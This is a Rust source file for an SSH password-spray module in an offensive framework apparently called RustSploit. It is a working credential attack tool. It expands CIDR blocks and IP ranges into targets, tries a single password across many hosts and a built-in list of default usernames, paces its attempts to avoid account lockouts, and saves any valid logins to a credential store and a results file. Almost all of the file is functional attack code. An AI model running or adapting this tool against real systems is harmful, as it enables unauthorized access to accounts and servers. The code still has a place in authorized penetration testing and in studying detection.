//! SSH Password Spray Module
//!
//! Based on SSHPWN framework - sprays single password across multiple targets/users.
//! Useful for avoiding account lockouts while testing common passwords.
//!
//! For authorized penetration testing only.

use anyhow::Context;
use anyhow::{Result, anyhow};
use colored::Colorize;
use ipnetwork::IpNetwork;
use ssh2::Session;
use std::{
    collections::HashSet,
    fs::File,
    io::{BufRead, BufReader, Write},
    sync::{
        Arc,
        atomic::{AtomicBool, AtomicU64, Ordering},
    },
    time::{Duration, Instant},
};
use tokio::{sync::Semaphore, task::spawn_blocking, time::sleep};

use crate::module::{Finding, FindingKind, ModuleCtx, ModuleOutcome};
use crate::utils::creds_helper;
use crate::utils::{cfg_prompt_default, cfg_prompt_required, cfg_prompt_yes_no};

pub(crate) fn info() -> crate::module_info::ModuleInfo {
    crate::module_info::ModuleInfo {
        name: "SSH Password Spray".to_string(),
        description: "Sprays a single password across multiple SSH targets and usernames. Avoids account lockouts by distributing attempts across hosts with configurable concurrency and delays.".to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![],
        disclosure_date: None,
        rank: crate::module_info::ModuleRank::Normal,
        default_port: Some(22),
    }
}

const DEFAULT_SSH_PORT: u16 = 22;
const DEFAULT_TIMEOUT_SECS: u64 = 10;
const DEFAULT_THREADS: usize = 20;
const PROGRESS_INTERVAL_SECS: u64 = 2;

fn display_banner() {
    if crate::utils::is_batch_mode() {
        return;
    }
    crate::mprintln!(
        "{}",
        "╔═══════════════════════════════════════════════════════════════════╗".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   SSH Password Spray                                              ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   Spray single password across multiple targets/users             ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║                                                                   ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   Benefits:                                                       ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   - Avoids account lockouts                                       ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   - Tests common passwords across many hosts                      ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   - Efficient for large network assessments                       ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "╚═══════════════════════════════════════════════════════════════════╝".cyan()
    );
    crate::mprintln!();
}

/// Wrap a bare IPv6 literal in brackets so downstream `host:port`
/// formatting and target parsing treat it as one host. (Named distinctly
/// from `crate::utils::normalize_target`, which validates/normalizes a
/// full target string and returns a `Result`.)
fn bracket_bare_ipv6(target: &str) -> String {
    let trimmed = target.trim();
    if trimmed.starts_with('[') && trimmed.contains(']') {
        trimmed.to_string()
    } else if trimmed.contains(':') && !trimmed.contains('.') && !trimmed.contains('/') {
        format!("[{}]", trimmed)
    } else {
        trimmed.to_string()
    }
}

/// Statistics tracking
struct Statistics {
    total_attempts: AtomicU64,
    successful: AtomicU64,
    failed: AtomicU64,
    errors: AtomicU64,
    start_time: Instant,
}

impl Statistics {
    fn new() -> Self {
        Self {
            total_attempts: AtomicU64::new(0),
            successful: AtomicU64::new(0),
            failed: AtomicU64::new(0),
            errors: AtomicU64::new(0),
            start_time: Instant::now(),
        }
    }

    fn record_attempt(&self, success: bool, error: bool) {
        self.total_attempts.fetch_add(1, Ordering::Relaxed);
        if error {
            self.errors.fetch_add(1, Ordering::Relaxed);
        } else if success {
            self.successful.fetch_add(1, Ordering::Relaxed);
        } else {
            self.failed.fetch_add(1, Ordering::Relaxed);
        }
    }

    fn print_progress(&self) {
        let total = self.total_attempts.load(Ordering::Relaxed);
        let success = self.successful.load(Ordering::Relaxed);
        let failed = self.failed.load(Ordering::Relaxed);
        let errors = self.errors.load(Ordering::Relaxed);
        let rate = crate::utils::stats::rate_per_sec(total, self.start_time.elapsed());

        crate::mprint!(
            "\r{} {} attempts | {} OK | {} fail | {} err | {:.1}/s    ",
            "[Progress]".cyan(),
            total.to_string().bold(),
            success.to_string().green(),
            failed,
            errors.to_string().red(),
            rate
        );
        if let Err(e) = std::io::Write::flush(&mut std::io::stdout()) {
            crate::meprintln!("[!] Flush error: {}", e);
        }
    }

    fn print_summary(&self) {
        crate::mprintln!();
        crate::mprintln!("{}", "=== Spray Summary ===".cyan().bold());
        crate::mprintln!(
            "Total attempts: {}",
            self.total_attempts.load(Ordering::Relaxed)
        );
        crate::mprintln!(
            "Successful: {}",
            self.successful.load(Ordering::Relaxed).to_string().green()
        );
        crate::mprintln!("Failed: {}", self.failed.load(Ordering::Relaxed));
        crate::mprintln!("Errors: {}", self.errors.load(Ordering::Relaxed));
        crate::mprintln!("Elapsed: {:.2}s", self.start_time.elapsed().as_secs_f64());
    }
}

/// Credential result
#[derive(Clone, Debug)]
pub(crate) struct SprayResult {
    pub host: String,
    pub port: u16,
    pub username: String,
    pub password: String,
}

/// Options controlling a password spray run.
pub(crate) struct SprayOptions {
    pub(crate) threads: usize,
    pub(crate) timeout_secs: u64,
    pub(crate) stop_on_success: bool,
}

/// Try SSH authentication
fn try_ssh_auth(
    socket_addr: std::net::SocketAddr,
    username: &str,
    password: &str,
    timeout_secs: u64,
) -> Result<bool> {
    let tcp = crate::utils::blocking_tcp_connect(&socket_addr, Duration::from_secs(timeout_secs))?;

    tcp.set_read_timeout(Some(Duration::from_secs(timeout_secs)))?;
    tcp.set_write_timeout(Some(Duration::from_secs(timeout_secs)))?;

    let mut sess = Session::new()?;
    // Bound the libssh2 session itself too (socket timeouts alone do not
    // cover handshake/auth round-trips on every libssh2 build).
    sess.set_timeout(u32::try_from(timeout_secs.saturating_mul(1000)).unwrap_or(u32::MAX));
    sess.set_tcp_stream(tcp);
    sess.handshake()?;

    match sess.userauth_password(username, password) {
        Ok(_) => Ok(sess.authenticated()),
        Err(e) => {
            // Only a genuine auth rejection (libssh2 -18/-19) is a clean Ok(false).
            // Transport/method errors propagate so the caller's retry loop engages
            // rather than recording a possibly-valid password as "wrong".
            if creds_helper::is_ssh_auth_rejection(&e) {
                tracing::debug!("SSH auth rejected: {e}");
                Ok(false)
            } else {
                Err(anyhow!("SSH auth transport error: {e}"))
            }
        }
    }
}

/// Parse targets from string (CIDR, range, single IP)
fn parse_targets(spec: &str, port: u16) -> Vec<(String, u16)> {
    let mut targets = Vec::new();

    for s in spec.split(&[',', ' ', '\n'][..]) {
        let s = s.trim();
        if s.is_empty() {
            continue;
        }

        // Try CIDR
        if s.contains('/')
            && let Ok(network) = s.parse::<IpNetwork>()
        {
            for ip in network.iter().take(65536) {
                targets.push((ip.to_string(), port));
            }
            continue;
        }

        // Try IP range (e.g., 192.168.1.1-254): the last dot-segment carries
        // the `start-end` range, everything before it is the base prefix.
        if s.contains('-') && s.contains('.') {
            let mut split = s.rsplitn(2, '.');
            if let (Some(last), Some(base)) = (split.next(), split.next())
                && let Some((start_str, end_str)) = last.split_once('-')
                && let (Ok(start), Ok(end)) = (start_str.parse::<u8>(), end_str.parse::<u8>())
            {
                for i in start..=end {
                    targets.push((format!("{}.{}", base, i), port));
                }
                continue;
            }
        }

        // Single IP/hostname
        targets.push((s.to_string(), port));
    }

    targets
}

/// Load list from file
fn load_list_from_file(path: &str) -> Result<Vec<String>> {
    let file = File::open(path)?;
    let reader = BufReader::new(file);
    let items: Vec<String> = reader
        .lines()
        .filter_map(|r| match r {
            Ok(l) => Some(l),
            Err(e) => {
                tracing::trace!("Skipping non-UTF-8 line: {e}");
                None
            }
        })
        .map(|l| l.trim().to_string())
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect();
    Ok(items)
}

/// Main spray function. `limiter`/`module_path` wire every attempt through
/// the hierarchical rate limiter (the module's `run()` passes its `ctx`
/// values); runs above `password_spray`'s callers that have no limiter can
/// pass `crate::rate_limit::shared()` and an empty path.
pub(crate) async fn password_spray(
    targets: Vec<(String, u16)>,
    usernames: &[String],
    password: &str,
    opts: SprayOptions,
    limiter: Arc<crate::rate_limit::GlobalLimiter>,
    module_path: String,
) -> Vec<SprayResult> {
    let total = targets.len().saturating_mul(usernames.len());
    crate::mprintln!(
        "{}",
        format!(
            "[*] Spraying '{}' against {} targets, {} users ({} total attempts)",
            password,
            targets.len(),
            usernames.len(),
            total
        )
        .cyan()
    );
    if opts.stop_on_success {
        crate::mprintln!(
            "{}",
            "[*] Stop-on-success enabled: will halt after first valid credential".yellow()
        );
    }

    let results = Arc::new(tokio::sync::Mutex::new(Vec::new()));
    let stats = Arc::new(Statistics::new());
    // Clamp the operator-supplied concurrency: 0 would park every worker forever
    // and a value above the semaphore's ceiling would panic in `Semaphore::new`
    // (same guard `run_bruteforce` applies).
    let threads = opts.threads.clamp(1, Semaphore::MAX_PERMITS);
    let timeout_secs = opts.timeout_secs;
    let stop_on_success = opts.stop_on_success;
    let semaphore = Arc::new(Semaphore::new(threads));
    let stop = Arc::new(AtomicBool::new(false));
    let success_stop = Arc::new(AtomicBool::new(false));

    // Progress reporter
    let stats_clone = Arc::clone(&stats);
    let stop_clone = Arc::clone(&stop);
    let progress_handle = tokio::spawn(async move {
        while !stop_clone.load(Ordering::Relaxed) {
            stats_clone.print_progress();
            sleep(Duration::from_secs(PROGRESS_INTERVAL_SECS)).await;
        }
    });

    // Spray tasks. Permits are acquired in the DISPATCH loop, before
    // spawning (the engine's pattern): spawning every (host, user) task up
    // front materializes unbounded task structs + clones for a large spray
    // even though only `threads` run at once.
    let cancel = crate::context::cancel_token();
    let mut handles = Vec::new();

    'spawn: for (host, port) in targets {
        if success_stop.load(Ordering::Relaxed) || cancel.is_cancelled() {
            break;
        }
        for user in usernames {
            if success_stop.load(Ordering::Relaxed) || cancel.is_cancelled() {
                break;
            }
            let permit = match semaphore.clone().acquire_owned().await {
                Ok(p) => p,
                Err(e) => {
                    crate::meprintln!("[!] Spray semaphore closed, stopping dispatch: {e}");
                    break 'spawn;
                }
            };
            let results = Arc::clone(&results);
            let stats = Arc::clone(&stats);
            let success_stop_clone = Arc::clone(&success_stop);
            let cancel_task = cancel.clone();
            let limiter = Arc::clone(&limiter);
            let module_path = module_path.clone();
            let host = host.clone();
            let user = user.clone();
            let password = password.to_string();

            let handle: tokio::task::JoinHandle<Result<()>> = tokio::spawn(async move {
                // Permit already held (acquired by dispatch). Re-check the
                // stop/cancel flags now that execution actually starts.
                if success_stop_clone.load(Ordering::Relaxed) || cancel_task.is_cancelled() {
                    drop(permit);
                    return Ok(());
                }

                const MAX_RETRIES: u32 = 2;
                let mut attempt = 0u32;

                loop {
                    if cancel_task.is_cancelled() {
                        break;
                    }
                    limiter.acquire(&module_path, &host).await;
                    let socket_addr =
                        match crate::utils::network::resolve_host_port_one(&host, port).await {
                            Ok(sa) => sa,
                            Err(e) => {
                                tracing::debug!("SSH target resolution error: {e}");
                                if attempt < MAX_RETRIES {
                                    attempt += 1;
                                    let delay_ms = 500u64.saturating_mul(1u64 << (attempt - 1));
                                    sleep(Duration::from_millis(delay_ms)).await;
                                    continue;
                                }
                                stats.record_attempt(false, true);
                                break;
                            }
                        };
                    let user_clone = user.clone();
                    let pass_clone = password.clone();

                    let result = spawn_blocking(move || {
                        try_ssh_auth(socket_addr, &user_clone, &pass_clone, timeout_secs)
                    })
                    .await;

                    match result {
                        Ok(Ok(true)) => {
                            stats.record_attempt(true, false);
                            let cred = SprayResult {
                                host: host.clone(),
                                port,
                                username: user.clone(),
                                password: password.clone(),
                            };
                            crate::mprintln!(
                                "\r{}",
                                format!(
                                    "[PWNED] {} (password redacted) @ {}",
                                    user,
                                    crate::utils::network::format_host_port(&host, port)
                                )
                                .red()
                                .bold()
                            );
                            if let Err(e) = std::io::Write::flush(&mut std::io::stdout()) {
                                crate::meprintln!("[!] Flush error: {}", e);
                            }
                            results.lock().await.push(cred);
                            // Persist credential to framework credential store
                            {
                                let id = crate::cred_store::store_credential(
                                    crate::cred_store::NewCred {
                                        host: &host,
                                        port,
                                        service: "ssh",
                                        username: &user,
                                        secret: &password,
                                        cred_type: crate::cred_store::CredType::Password,
                                        source_module: "creds/generic/ssh_spray",
                                    },
                                )
                                .await;
                                if id.is_none() {
                                    crate::meprintln!("[!] Failed to store credential");
                                }
                            }
                            // Signal stop if stop_on_success is enabled
                            if stop_on_success {
                                success_stop_clone.store(true, Ordering::Relaxed);
                            }
                            break;
                        }
                        Ok(Ok(false)) => {
                            stats.record_attempt(false, false);
                            break;
                        }
                        Ok(Err(e)) => {
                            tracing::debug!("SSH connection error: {e}");
                            // Connection error — retry with exponential backoff
                            if attempt < MAX_RETRIES {
                                attempt += 1;
                                // Exponential backoff: 500ms, 1000ms
                                let delay_ms = 500u64 * (1u64 << (attempt - 1));
                                sleep(Duration::from_millis(delay_ms)).await;
                                continue;
                            }
                            stats.record_attempt(false, true);
                            break;
                        }
                        Err(e) => {
                            tracing::debug!("timeout: {e}");
                            // Connection error — retry with exponential backoff
                            if attempt < MAX_RETRIES {
                                attempt += 1;
                                // Exponential backoff: 500ms, 1000ms
                                let delay_ms = 500u64 * (1u64 << (attempt - 1));
                                sleep(Duration::from_millis(delay_ms)).await;
                                continue;
                            }
                            stats.record_attempt(false, true);
                            break;
                        }
                    }
                }
                drop(permit);
                Ok(())
            });

            handles.push(handle);
        }
    }

    // Wait for all tasks
    for handle in handles {
        if let Err(e) = handle.await {
            crate::meprintln!("[!] Task error: {}", e);
        }
    }

    // Stop progress reporter
    stop.store(true, Ordering::Relaxed);
    if let Err(e) = progress_handle.await {
        crate::meprintln!("[!] Progress task error: {}", e);
    }

    // Print summary
    stats.print_summary();

    let results = results.lock().await;
    results.clone()
}

/// Save results to file
fn save_results(results: &[SprayResult], path: &str) -> Result<()> {
    use std::os::unix::fs::OpenOptionsExt;
    let mut opts = std::fs::OpenOptions::new();
    opts.write(true).create(true).truncate(true);
    opts.mode(0o600);
    let mut file = opts.open(path).context("open ssh_spray results file")?;
    use std::os::unix::fs::PermissionsExt;
    // mode(0o600) only applies at creation; tighten an existing file too.
    if let Err(e) = file.set_permissions(std::fs::Permissions::from_mode(0o600)) {
        crate::meprintln!("[!] could not tighten output file permissions to 0600: {e}");
    }

    writeln!(file, "# SSH Password Spray Results")?;
    writeln!(file, "# Generated by RustSploit")?;
    writeln!(file, "# Total: {} credentials found", results.len())?;
    writeln!(file)?;

    for result in results {
        writeln!(
            file,
            "{}:{} @ {}",
            result.username,
            result.password,
            crate::utils::network::format_host_port(&result.host, result.port)
        )?;
    }

    crate::mprintln!("{}", format!("[+] Results saved to: {}", path).green());
    Ok(())
}

/// Default usernames to spray
const DEFAULT_USERNAMES: &[&str] = &[
    "root",
    "admin",
    "user",
    "administrator",
    "ubuntu",
    "guest",
    "test",
    "oracle",
    "postgres",
    "mysql",
];

/// Main entry point
pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let target = ctx
        .target
        .as_single()
        .context("ssh_spray requires a single-host target")?;
    display_banner();

    // Get password to spray
    let password = cfg_prompt_required("password", "Password to spray").await?;

    // Get port
    let port: u16 = match cfg_prompt_default("ssh_port", "SSH Port", "22")
        .await?
        .parse()
    {
        Ok(p) => p,
        Err(e) => {
            crate::meprintln!(
                "[!] Invalid port value, using default {}: {}",
                DEFAULT_SSH_PORT,
                e
            );
            DEFAULT_SSH_PORT
        }
    };

    // Get additional targets
    let more_targets = cfg_prompt_default(
        "additional_targets",
        "Additional targets (comma-separated, CIDR, or leave empty)",
        "",
    )
    .await?;

    // Load targets from file?
    let targets_file_path =
        if cfg_prompt_yes_no("load_targets_file", "Load targets from file?", false).await? {
            let file_path = cfg_prompt_required("targets_file", "File path").await?;
            if file_path.is_empty() {
                None
            } else {
                Some(file_path)
            }
        } else {
            None
        };

    // Load usernames from file?
    let username_file_path =
        if cfg_prompt_yes_no("load_usernames_file", "Load usernames from file?", false).await? {
            let file_path = cfg_prompt_required("username_file", "Username file path").await?;
            if file_path.is_empty() {
                None
            } else {
                Some(file_path)
            }
        } else {
            None
        };

    let use_default_usernames = if username_file_path.is_some() {
        cfg_prompt_yes_no(
            "use_default_usernames",
            "Also test default usernames?",
            true,
        )
        .await?
    } else {
        true
    };

    // Get scan options
    let threads: usize = cfg_prompt_default(
        "concurrency",
        "Concurrent threads",
        &DEFAULT_THREADS.to_string(),
    )
    .await?
    .parse()
    .unwrap_or(DEFAULT_THREADS);
    let timeout: u64 = cfg_prompt_default(
        "timeout",
        "Connection timeout (seconds)",
        &DEFAULT_TIMEOUT_SECS.to_string(),
    )
    .await?
    .parse()
    .unwrap_or(DEFAULT_TIMEOUT_SECS)
    .clamp(1, 120);

    let stop_on_success =
        cfg_prompt_yes_no("stop_on_success", "Stop on first success?", false).await?;

    // Save prompts BEFORE the spray: every prompt must be answerable up
    // front so the scheduler's prompt-harvest dry run can collect it (the
    // old after-spray prompt could never be harvested and only appeared
    // when something was found).
    let save_path: Option<String> =
        if cfg_prompt_yes_no("save_results", "Save results to file?", true).await? {
            let raw =
                cfg_prompt_default("output_file", "Output file", "ssh_sweep_results.txt").await?;
            // Force basename only — no directory traversal
            let output_path = std::path::Path::new(&raw)
                .file_name()
                .map(|n| n.to_string_lossy().to_string())
                .unwrap_or_else(|| "ssh_sweep_results.txt".to_string());
            if output_path.is_empty() || output_path.starts_with('.') {
                crate::mprintln!("{}", "[-] Invalid output filename".red());
                None
            } else {
                Some(output_path)
            }
        } else {
            None
        };

    if ctx.prompt_only || ctx.is_cancelled() {
        return Ok(ModuleOutcome::ok());
    }

    if password.is_empty() {
        return Err(anyhow!("Password is required"));
    }

    // Build target list
    let mut targets = Vec::new();

    let host = bracket_bare_ipv6(target);
    if !host.is_empty() {
        crate::mprintln!("{}", format!("[*] Initial target: {}", host).cyan());
        targets.extend(parse_targets(&host, port));
    }

    if !more_targets.is_empty() {
        targets.extend(parse_targets(&more_targets, port));
    }

    if let Some(file_path) = targets_file_path {
        let loaded = spawn_blocking(move || load_list_from_file(&file_path))
            .await
            .context("targets file loader task failed")?;
        match loaded {
            Ok(file_targets) => {
                crate::mprintln!(
                    "{}",
                    format!("[*] Loaded {} targets from file", file_targets.len()).cyan()
                );
                for t in file_targets {
                    targets.extend(parse_targets(&t, port));
                }
            }
            Err(e) => {
                crate::mprintln!("{}", format!("[-] Failed to load file: {}", e).red());
            }
        }
    }

    // Deduplicate targets
    let unique: HashSet<_> = targets.into_iter().collect();
    let targets: Vec<_> = unique.into_iter().collect();

    if targets.is_empty() {
        return Err(anyhow!("No targets specified"));
    }

    crate::mprintln!(
        "{}",
        format!("[*] Total unique targets: {}", targets.len()).cyan()
    );

    // Load usernames
    let mut usernames: Vec<String> = Vec::new();

    if let Some(file_path) = username_file_path {
        let loaded = spawn_blocking(move || load_list_from_file(&file_path))
            .await
            .context("username file loader task failed")?;
        match loaded {
            Ok(loaded) => {
                crate::mprintln!(
                    "{}",
                    format!("[*] Loaded {} usernames from file", loaded.len()).cyan()
                );
                usernames.extend(loaded);
            }
            Err(e) => {
                crate::mprintln!("{}", format!("[-] Failed to load file: {}", e).red());
            }
        }
    }

    // Add default usernames?
    if usernames.is_empty() || use_default_usernames {
        for user in DEFAULT_USERNAMES {
            if !usernames.contains(&user.to_string()) {
                usernames.push(user.to_string());
            }
        }
    }

    if usernames.is_empty() {
        return Err(anyhow!("No usernames to test"));
    }

    crate::mprintln!();

    // Run spray
    let results = password_spray(
        targets,
        &usernames,
        &password,
        SprayOptions {
            threads,
            timeout_secs: timeout,
            stop_on_success,
        },
        ctx.limiter.clone(),
        ctx.module_path.clone(),
    )
    .await;

    // Save results?
    if !results.is_empty()
        && let Some(path) = save_path
    {
        let results_for_save = results.clone();
        match spawn_blocking(move || save_results(&results_for_save, &path)).await {
            Ok(Ok(())) => {}
            Ok(Err(e)) => {
                crate::mprintln!("{}", format!("[-] Failed to save: {}", e).red());
            }
            Err(e) => {
                crate::mprintln!("{}", format!("[-] Failed to save: {}", e).red());
            }
        }
    }

    crate::mprintln!();
    crate::mprintln!(
        "{}",
        format!(
            "[*] Password spray complete. Found {} valid credentials.",
            results.len()
        )
        .green()
    );

    let mut outcome = ModuleOutcome::ok();
    for r in &results {
        let host_port = crate::utils::network::format_host_port(&r.host, r.port);
        outcome.findings.push(Finding {
            target: r.host.clone(),
            kind: FindingKind::Credential,
            message: format!(
                "SSH credential valid for user '{}' on {} (password redacted)",
                r.username, host_port
            ),
            data: Some(serde_json::json!({
                "service": "ssh",
                "port": r.port,
                "username": r.username,
                "password": "[redacted]",
            })),
        });
    }

    Ok(outcome)
}

#[cfg(test)]
mod tests {
    use super::parse_targets;

    #[test]
    fn range_targets_expand() {
        // audit-allow: test
        let want: Vec<(String, u16)> = (1..=3).map(|i| (format!("192.168.1.{i}"), 22)).collect();
        assert_eq!(parse_targets("192.168.1.1-3", 22), want); // audit-allow: test
    }

    #[test]
    fn single_and_list_targets() {
        // audit-allow: test
        let want = vec![("10.0.0.9".to_string(), 2222)];
        assert_eq!(parse_targets("10.0.0.9", 2222), want); // audit-allow: test
        assert_eq!(parse_targets("10.0.0.1, 10.0.0.2", 22).len(), 2); // audit-allow: test
        assert!(parse_targets("", 22).is_empty()); // audit-allow: test
        assert!(parse_targets(" , ", 22).is_empty()); // audit-allow: test
    }

    #[test]
    fn cidr_targets_expand() {
        // audit-allow: test
        assert_eq!(parse_targets("10.0.0.0/30", 22).len(), 4); // audit-allow: test
    }
}

crate::register_native_module!(crate::module::Category::Creds, "generic/ssh_spray", native);
